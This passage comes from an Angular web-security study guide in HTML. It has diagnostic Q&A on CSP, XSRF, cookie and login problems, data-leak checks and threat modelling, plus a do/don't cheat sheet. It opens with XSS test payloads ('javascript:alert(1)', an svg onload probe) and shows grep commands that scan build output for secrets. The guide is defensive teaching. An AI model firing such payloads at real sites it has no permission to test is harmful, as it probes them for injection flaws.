javascript:alert(1)
&lt;svg onload=alert(1)&gt;</code></div>
        </li>
        <li><strong>Check backend</strong> — Are server responses escaped?</li>
        <li><strong>Verify CSP</strong> — Open DevTools → Network → check response headers</li>
        <li><strong>Run automated tools</strong> — OWASP ZAP, Burp Suite, Snyk</li>
    </ol>
</div>

<div class="doubt">
    <div class="doubt-q">Q13 (Diagnostic): CSP is blocking my legitimate scripts. How to debug?</div>

    <p><strong>Debugging Steps:</strong></p>
    <ol>
        <li><strong>Open browser DevTools → Console</strong> — CSP violations logged there</li>
        <li><strong>Read the error message</strong>:
            <div class="code-block"><code>Refused to load the script 'https://cdn.example.com/lib.js'
because it violates the following Content Security Policy directive:
"script-src 'self' 'nonce-xyz123'".</code></div>
        </li>
        <li><strong>Options to fix:</strong>
            <ul>
                <li>Add domain to CSP allowlist</li>
                <li>Add nonce to script (if you control it)</li>
                <li>Move script to same origin (self-host)</li>
                <li>Use SRI hash if external</li>
            </ul>
        </li>
        <li><strong>Enable report-only mode first</strong>:
            <div class="code-block"><code>Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-violations</code></div>
        </li>
        <li><strong>Monitor violation reports</strong> — Adjust policy based on real usage</li>
    </ol>

    <div class="mindmap">
        <strong>🧠 Strategy:</strong>
        Start with strict CSP in <code>report-only</code> mode → collect violations for a week → adjust policy → then enforce.
    </div>
</div>

<div class="doubt">
    <div class="doubt-q">Q14 (Diagnostic): "unsafe value in resource URL context" warning — what to do?</div>

    <p><strong>Symptom:</strong> Iframe shows nothing, console warning appears.</p>

    <p><strong>Root Cause:</strong> You bound a URL to a Resource URL context (iframe src, script src) without marking it trusted.</p>

    <p><strong>Fix Decision Tree:</strong></p>
    <div class="code-block"><code>Is the URL truly user-controlled?
├── YES → BLOCK IT. Show a preview instead of iframe.
│         Or use a sandbox iframe with strict CSP.
│
└── NO (you built the URL from safe pieces)
    ├── Then use bypassSecurityTrustResourceUrl
    │
    └── Construct URL as close to input as possible
        // BAD: bypass whole URL from user
        // GOOD: bypass only the assembled safe URL
        const safeUrl = 'https://youtube.com/embed/' + videoId;
        this.videoUrl = sanitizer.bypassSecurityTrustResourceUrl(safeUrl);</code></div>
</div>

<div class="doubt">
    <div class="doubt-q">Q15 (Diagnostic): XSRF interceptor not working. What's wrong?</div>

    <p><strong>Common Causes:</strong></p>
    <table>
        <tbody><tr>
            <th>Symptom</th>
            <th>Likely Cause</th>
            <th>Fix</th>
        </tr>
        <tr>
            <td>Header not sent</td>
            <td>Cookie not readable (httpOnly)</td>
            <td>XSRF cookie must NOT be httpOnly</td>
        </tr>
        <tr>
            <td>Cross-origin request</td>
            <td>Angular skips XSRF for absolute URLs</td>
            <td>Explicitly configure allowed hosts</td>
        </tr>
        <tr>
            <td>Custom cookie name</td>
            <td>Backend uses different name</td>
            <td><code>withXsrfConfiguration({ cookieName: 'CUSTOM' })</code></td>
        </tr>
        <tr>
            <td>Only GET requests</td>
            <td>XSRF only added to mutating methods</td>
            <td>Not a bug — GET doesn't need XSRF</td>
        </tr>
        <tr>
            <td>Server rejects still</td>
            <td>Backend not comparing header to cookie</td>
            <td>Fix backend validation logic</td>
        </tr>
    </tbody></table>
</div>

<div class="doubt">
    <div class="doubt-q">Q16 (Diagnostic): How to know if your app is leaking sensitive data?</div>

    <p><strong>Checklist:</strong></p>
    <ol>
        <li><strong>Check DevTools → Network tab</strong> — What data is sent to which domains?</li>
        <li><strong>Check localStorage/sessionStorage</strong> — Any tokens, PII, secrets?</li>
        <li><strong>Check console logs</strong> — Are you accidentally logging user data?</li>
        <li><strong>Check bundle</strong> — Any hardcoded API keys, secrets in JS files?
            <div class="code-block"><code>ng build --prod
grep -r "sk_" dist/  # Stripe keys
grep -r "api_key" dist/
grep -r "password" dist/</code></div>
        </li>
        <li><strong>Check error tracking</strong> — Sentry/Datadog scrubbing PII?</li>
        <li><strong>Check source maps</strong> — Not deployed to production?</li>
        <li><strong>Check third-party scripts</strong> — What data are they collecting?</li>
    </ol>
</div>

<div class="doubt">
    <div class="doubt-q">Q17 (Diagnostic): Login works but immediately logs out. Debug flow?</div>

    <p><strong>Common Causes:</strong></p>
    <ol>
        <li><strong>Cookie not set:</strong> Check DevTools → Application → Cookies. Is JWT there?</li>
        <li><strong>SameSite issue:</strong> Cookie with <code>SameSite=Strict</code> doesn't send cross-domain</li>
        <li><strong>Secure flag on HTTP:</strong> Cookie marked <code>Secure</code> won't send over HTTP</li>
        <li><strong>Missing withCredentials:</strong> Request not including cookie
            <div class="code-block"><code>req.clone({ withCredentials: true })</code></div>
        </li>
        <li><strong>CORS misconfig:</strong> Backend missing <code>Access-Control-Allow-Credentials: true</code></li>
        <li><strong>Interceptor loop:</strong> 401 triggers refresh which triggers 401 → infinite loop</li>
        <li><strong>Token expiry:</strong> Access token expired immediately, refresh failing</li>
    </ol>
</div>

<div class="doubt">
    <div class="doubt-q">Q18 (Diagnostic): How to threat-model an Angular application?</div>

    <p><strong>STRIDE Framework:</strong></p>
    <table>
        <tbody><tr>
            <th>Threat</th>
            <th>Angular Concern</th>
        </tr>
        <tr>
            <td><strong>S</strong>poofing (identity)</td>
            <td>Weak auth → JWT theft, session hijack</td>
        </tr>
        <tr>
            <td><strong>T</strong>ampering (data)</td>
            <td>XSS modifying DOM, CSRF changing data</td>
        </tr>
        <tr>
            <td><strong>R</strong>epudiation (deniability)</td>
            <td>Missing audit logs</td>
        </tr>
        <tr>
            <td><strong>I</strong>nformation Disclosure</td>
            <td>API keys in bundle, PII in localStorage</td>
        </tr>
        <tr>
            <td><strong>D</strong>enial of Service</td>
            <td>Client-side infinite loops, memory leaks</td>
        </tr>
        <tr>
            <td><strong>E</strong>levation of Privilege</td>
            <td>Frontend-only role checks bypassed</td>
        </tr>
    </tbody></table>

    <div class="action-items">
        <strong>📋 For Each Threat:</strong>
        <ul>
            <li>Identify entry points (forms, URLs, APIs)</li>
            <li>List assets attackers want (tokens, PII, admin access)</li>
            <li>Map attack vectors (XSS, CSRF, etc.)</li>
            <li>Document mitigations (sanitization, XSRF, backend validation)</li>
            <li>Test each mitigation with adversarial inputs</li>
        </ul>
    </div>
</div>

<div class="doubt">
    <div class="doubt-q">Q19 (Diagnostic): Third-party npm package with vulnerability. What to do?</div>

    <p><strong>Response Plan:</strong></p>
    <ol>
        <li><strong>Run audit:</strong> <code>npm audit</code> or <code>ng update</code></li>
        <li><strong>Assess severity:</strong> Critical/High → fix now. Low/Info → schedule</li>
        <li><strong>Check exposure:</strong> Is the vulnerable code path used in prod?</li>
        <li><strong>Options:</strong>
            <ul>
                <li>Upgrade package</li>
                <li>Use <code>overrides</code> in <code>package.json</code></li>
                <li>Patch with <code>patch-package</code></li>
                <li>Remove package if unused</li>
            </ul>
        </li>
        <li><strong>Automate:</strong> Snyk, Dependabot, Renovate for continuous scanning</li>
        <li><strong>Add to CI/CD:</strong> Fail build on high-severity vulnerabilities</li>
    </ol>
</div>

<!-- ============================================ -->
<!-- FINAL CHECKLIST -->
<!-- ============================================ -->
<h2>6. Security Cheat Sheet</h2>

<div class="concept">
    <div class="grid-2">
        <div>
            <strong>✅ DO</strong>
            <ul>
                <li>Trust Angular's default sanitization</li>
                <li>Use <code>{{ }}</code> over <code>[innerHTML]</code></li>
                <li>Use <code>[href]</code> for URLs (Angular sanitizes)</li>
                <li>Keep AOT compiler on (default)</li>
                <li>Configure CSP + Trusted Types on backend</li>
                <li>JWT in httpOnly cookie OR in memory</li>
                <li>Enable XSRF for cookie-based auth</li>
                <li>Configure <code>allowedHosts</code> for SSR</li>
                <li>Keep Angular updated (security patches)</li>
                <li>HTTPS everywhere</li>
            </ul>
        </div>
        <div>
            <strong>❌ DON'T</strong>
            <ul>
                <li>Use <code>bypassSecurityTrust*</code> on user input</li>
                <li>Store JWT in localStorage/sessionStorage</li>
                <li>Manipulate DOM via <code>elementRef.nativeElement</code></li>
                <li>Build templates from user strings</li>
                <li>Use JIT compiler in production</li>
                <li>Generate HTML on server without escaping</li>
                <li>Trust <code>X-Forwarded-*</code> headers by default</li>
                <li>Use <code>*</code> in <code>allowedHosts</code> (SSRF risk)</li>
                <li>Disable XSRF unless you know why</li>
                <li>Alter your Angular copy (breaks security updates)</li>
            </ul>
        </div>
    </div>
</div>

<!-- QUICK MIND MAP -->
<div class="principle">
    <strong>🎯 Remember 5 Things</strong>
    <ol>
        <li><strong>Angular auto-sanitizes</strong> — trust the default</li>
        <li><strong>Never bypass with user input</strong> — that's giving attacker keys</li>
        <li><strong>CSP + Trusted Types</strong> = defense-in-depth (backend sets headers)</li>
        <li><strong>XSRF for cookies</strong>, not needed for header-based JWT</li>
        <li><strong>JWT in memory or httpOnly cookie</strong>, never localStorage</li>
    </ol>
</div>

</div>`;
